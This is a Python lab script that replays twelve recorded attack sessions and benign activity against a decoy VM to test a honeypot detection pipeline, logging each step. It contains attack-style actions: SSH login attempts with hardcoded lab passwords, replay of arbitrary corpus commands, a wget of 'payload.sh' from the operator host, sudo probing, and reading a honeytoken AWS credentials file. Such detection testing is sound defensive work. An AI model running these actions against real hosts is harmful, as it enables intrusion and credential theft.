"""Live replay of the 12 attack sessions plus benign activity against the lab decoy host (T14/T15).

Runs on WINDOWS Python (or anywhere with paramiko) and talks only to the host-only IP of the decoy VM.
Each corpus observation is mapped to a live action through the KB native trigger
(``kb.lookup(decoy_type, action).native``); no action names are used here. Every step is written to an
action log (JSONL) so T15 can correlate live events with what was sent.

    python scripts/lab_attack.py --decoy 192.168.60.11 --dry-run
    python scripts/lab_attack.py --decoy 192.168.60.11 --key C:/lab/keys/lab_admin --payload-bind 192.168.60.1

Passwords below are lab-only decoy values, not secrets. paramiko is imported lazily (``--dry-run`` needs none).
"""

from __future__ import annotations

import argparse
import json
import re
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from collections.abc import Callable
from datetime import UTC, datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))

from mirage_mesh.evaluation.corpus import read_jsonl  # noqa: E402
from mirage_mesh.kb.loader import default_kb  # noqa: E402
from mirage_mesh.schema.vocab import LAYER_TO_TYPE  # noqa: E402

COWRIE_PORT, SSHD_PORT, HTTP_PORT = 22, 2200, 8080
COWRIE_USER, COWRIE_PASSWORD = "root", "lab-decoy-root-pw"  # matches deploy/cowrie/userdb.txt
ACCOUNT, ACCOUNT_PASSWORD = "backup-admin", "Mirage-Lab-Not-A-Secret-1"  # matches provision-decoy.sh
HONEYTOKEN = "/opt/backup/.aws/credentials"
OTHER_WATCHED = "/opt/backup/.aws/config"
PAYLOAD = b"# lab payload: harmless text, does nothing\n"
_LOGIN = re.compile(r"login attempt \[(?P<user>[^/\]]*)/")


class Target:
    def __init__(self, host: str, key: str | None, payload_url: str, timeout: float = 15.0) -> None:
        self.host, self.key, self.payload_url, self.timeout = host, key, payload_url, timeout

    # ---- primitives (paramiko imported lazily) ----
    def _ssh(self, port: int, user: str, *, password: str | None = None, key: bool = False) -> Any:
        import paramiko

        c = paramiko.SSHClient()
        c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        c.connect(self.host, port=port, username=user, password=password,
                  key_filename=self.key if key else None, allow_agent=False, look_for_keys=False,
                  timeout=self.timeout, banner_timeout=self.timeout, auth_timeout=self.timeout)
        return c

    def _exec(self, c: Any, command: str, pty: bool = False) -> str:
        _, out, err = c.exec_command(command, timeout=self.timeout, get_pty=pty)
        return (out.read() + err.read()).decode("utf-8", "replace")[:300]

    def _login_fail(self, port: int, user: str) -> str:
        try:
            self._ssh(port, user, password=f"wrong-{time.time_ns()}").close()
            return "UNEXPECTED: login succeeded"
        except Exception as exc:  # AuthenticationException is the expected outcome
            return f"rejected ({type(exc).__name__})"

    def _http(self, method: str, path: str, form: dict[str, str] | None = None) -> str:
        data = urllib.parse.urlencode(form).encode() if form is not None else None
        req = urllib.request.Request(f"http://{self.host}:{HTTP_PORT}{path}", data=data, method=method)
        try:
            with urllib.request.urlopen(req, timeout=self.timeout) as r:
                return f"http {r.status}"
        except urllib.error.HTTPError as exc:
            return f"http {exc.code}"

    # ---- attack handlers, keyed by KB native trigger ----
    def a_connect(self, obs: dict[str, Any], raw: Any) -> str:
        import socket

        with socket.create_connection((self.host, COWRIE_PORT), timeout=self.timeout) as s:
            return "banner " + s.recv(64).decode("ascii", "replace").strip()

    def a_login_failed(self, obs: dict[str, Any], raw: Any) -> str:
        m = _LOGIN.search(str(raw.get("message", ""))) if isinstance(raw, dict) else None
        return self._login_fail(COWRIE_PORT, (m["user"] if m else "admin") or "admin")

    def a_login_success(self, obs: dict[str, Any], raw: Any) -> str:
        c = self._ssh(COWRIE_PORT, COWRIE_USER, password=COWRIE_PASSWORD)
        c.close()
        return "login ok"

    def a_command(self, obs: dict[str, Any], raw: Any) -> str:
        cmd = str(raw.get("input", "uname -a")) if isinstance(raw, dict) else "uname -a"
        c = self._ssh(COWRIE_PORT, COWRIE_USER, password=COWRIE_PASSWORD)
        try:
            return self._exec(c, cmd)
        finally:
            c.close()

    def a_download(self, obs: dict[str, Any], raw: Any) -> str:
        c = self._ssh(COWRIE_PORT, COWRIE_USER, password=COWRIE_PASSWORD)
        try:
            return "wget: " + self._exec(c, f"wget {self.payload_url}")
        finally:
            c.close()

    def a_auth_failure(self, obs: dict[str, Any], raw: Any) -> str:
        return self._login_fail(SSHD_PORT, ACCOUNT)

    def a_session(self, obs: dict[str, Any], raw: Any) -> str:
        c = self._ssh(SSHD_PORT, ACCOUNT, password=ACCOUNT_PASSWORD)
        try:
            return self._exec(c, "id")
        finally:
            c.close()

    def a_sudo(self, obs: dict[str, Any], raw: Any) -> str:
        c = self._ssh(SSHD_PORT, ACCOUNT, password=ACCOUNT_PASSWORD)
        try:
            return self._exec(c, "echo x | sudo -S -p '' /usr/bin/id", pty=True)
        finally:
            c.close()

    def a_page_view(self, obs: dict[str, Any], raw: Any) -> str:
        return self._http("GET", "/admin")

    def a_page_post(self, obs: dict[str, Any], raw: Any) -> str:
        form = raw.get("form", {}) if isinstance(raw, dict) else {}
        return self._http("POST", "/admin", {"username": str(form.get("username", "admin")), "password": "lab-fake"})

    def a_audit_hit(self, obs: dict[str, Any], raw: Any) -> str:
        c = self._ssh(SSHD_PORT, ACCOUNT, password=ACCOUNT_PASSWORD)
        try:
            return self._exec(c, f"cat {HONEYTOKEN} >/dev/null && echo read")
        finally:
            c.close()

    # ---- benign handlers, keyed by corpus category ----
    def b_key_login(self, i: int) -> str:
        c = self._ssh(SSHD_PORT, "alice", key=True)
        try:
            return self._exec(c, "true") or "ok"
        finally:
            c.close()

    def b_sudo_admin(self, i: int) -> str:
        c = self._ssh(SSHD_PORT, "alice", key=True)
        try:
            return self._exec(c, "sudo -n /usr/bin/id") or "ok"
        finally:
            c.close()

    def b_failed_other(self, i: int) -> str:
        return self._login_fail(SSHD_PORT, "deploy")

    def b_cron(self, i: int) -> str:
        return "no action: the provisioned cron job produces these lines on its own"

    def b_audit_other_key(self, i: int) -> str:
        c = self._ssh(SSHD_PORT, "alice", key=True)
        try:
            return self._exec(c, f"cat {OTHER_WATCHED} >/dev/null && echo read")
        finally:
            c.close()

    def b_http_other(self, i: int) -> str:
        return self._http("GET", ("/", "/robots.txt", "/administrator", "/login")[i % 4])

    def b_lookalike(self, i: int) -> str:
        return self._login_fail(SSHD_PORT, ("backup-adm", "backup_admin", "Backup-Admin", "backup-admin2")[i % 4])


ATTACK: dict[str, str] = {  # KB native trigger -> Target method (native strings are KB data, not action names)
    "cowrie.session.connect": "a_connect",
    "cowrie.login.failed": "a_login_failed",
    "cowrie.login.success": "a_login_success",
    "cowrie.command.input": "a_command",
    "cowrie.session.file_download": "a_download",
    "sshd.failed_password": "a_auth_failure",
    "pam.session_open": "a_session",
    "sudo.command": "a_sudo",
    "GET /admin": "a_page_view",
    "POST /admin": "a_page_post",
    "auditd.watch_hit": "a_audit_hit",
}
BENIGN = ("key_login", "sudo_admin", "failed_other", "cron", "audit_other_key", "http_other", "lookalike")


def native_of(obs: dict[str, Any]) -> str:
    exp = obs["expected"]
    entry = default_kb().lookup(LAYER_TO_TYPE[obs["layer"]], exp["action"])
    if entry is None:
        raise ValueError(f"{obs['id']}: no KB entry")
    return entry.native


def raw_of(obs: dict[str, Any]) -> Any:
    raw = obs["raw"]
    if obs["layer"] == "network":
        return json.loads(raw)
    return {"form": raw.get("form", {})} if isinstance(raw, dict) else {}


def now() -> str:
    return datetime.now(UTC).isoformat(timespec="milliseconds").replace("+00:00", "Z")


def plan(attack: list[dict[str, Any]], benign_per_category: int) -> list[dict[str, Any]]:
    steps: list[dict[str, Any]] = []
    for obs in attack:
        steps.append({"kind": "attack", "id": obs["id"], "session": obs["session"], "layer": obs["layer"],
                      "native": native_of(obs), "expected_event": True, "obs": obs})
    for cat in BENIGN:
        for i in range(benign_per_category):
            steps.append({"kind": "benign", "id": f"L-{cat}-{i + 1:02d}", "session": "benign", "layer": None,
                          "category": cat, "expected_event": False, "i": i})
    return steps


def execute(step: dict[str, Any], target: Target, dry: bool) -> str:
    if dry:
        return "dry-run"
    try:
        if step["kind"] == "attack":
            return str(getattr(target, ATTACK[step["native"]])(step["obs"], raw_of(step["obs"])))
        return str(getattr(target, "b_" + step["category"])(step["i"]))
    except Exception as exc:
        return f"error: {type(exc).__name__}: {exc}"[:300]


def serve_payload(bind: str, port: int) -> ThreadingHTTPServer:
    class H(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            self.send_response(200)
            self.send_header("Content-Length", str(len(PAYLOAD)))
            self.end_headers()
            self.wfile.write(PAYLOAD)

        def log_message(self, *a: object) -> None:
            pass

    srv = ThreadingHTTPServer((bind, port), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def main(argv: list[str] | None = None, sleep: Callable[[float], None] = time.sleep) -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--decoy", default="192.168.60.11", help="decoy host-only IP")
    ap.add_argument("--key", help="private key for the benign admin user (alice)")
    ap.add_argument("--payload-bind", default="192.168.60.1", help="host-only IP of this Windows host")
    ap.add_argument("--payload-port", type=int, default=8000)
    ap.add_argument("--benign-per-category", type=int, default=5)
    ap.add_argument("--only", choices=("attack", "benign", "all"), default="all")
    ap.add_argument("--pause", type=float, default=0.5, help="seconds between steps")
    ap.add_argument("--out", default=str(ROOT / "results" / "lab_actions.jsonl"))
    ap.add_argument("--dry-run", action="store_true")
    a = ap.parse_args(argv)
    steps = plan(read_jsonl(ROOT / "corpora" / "attack" / "attack.jsonl"), a.benign_per_category)
    steps = [s for s in steps if a.only in ("all", s["kind"])]
    unmapped = sorted({s["native"] for s in steps if s["kind"] == "attack" and s["native"] not in ATTACK})
    if unmapped:
        print(f"no live mapping for native trigger(s): {unmapped}", file=sys.stderr)
        return 2
    srv = None if a.dry_run else serve_payload(a.payload_bind, a.payload_port)
    target = Target(a.decoy, a.key, f"http://{a.payload_bind}:{a.payload_port}/payload.sh")
    out = Path(a.out)
    out.parent.mkdir(parents=True, exist_ok=True)
    with out.open("a", encoding="utf-8", newline="\n") as fh:
        for s in steps:
            t0 = now()
            outcome = execute(s, target, a.dry_run)
            rec = {k: v for k, v in s.items() if k not in ("obs", "i")}
            rec.update(t_start=t0, t_end=now(), outcome=outcome, decoy=a.decoy, label="VirtualBox on WSL2 hypervisor")
            fh.write(json.dumps(rec, sort_keys=True) + "\n")
            fh.flush()
            if not a.dry_run:
                sleep(a.pause)
    if srv:
        srv.shutdown()
    print(f"{len(steps)} steps written to {out}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
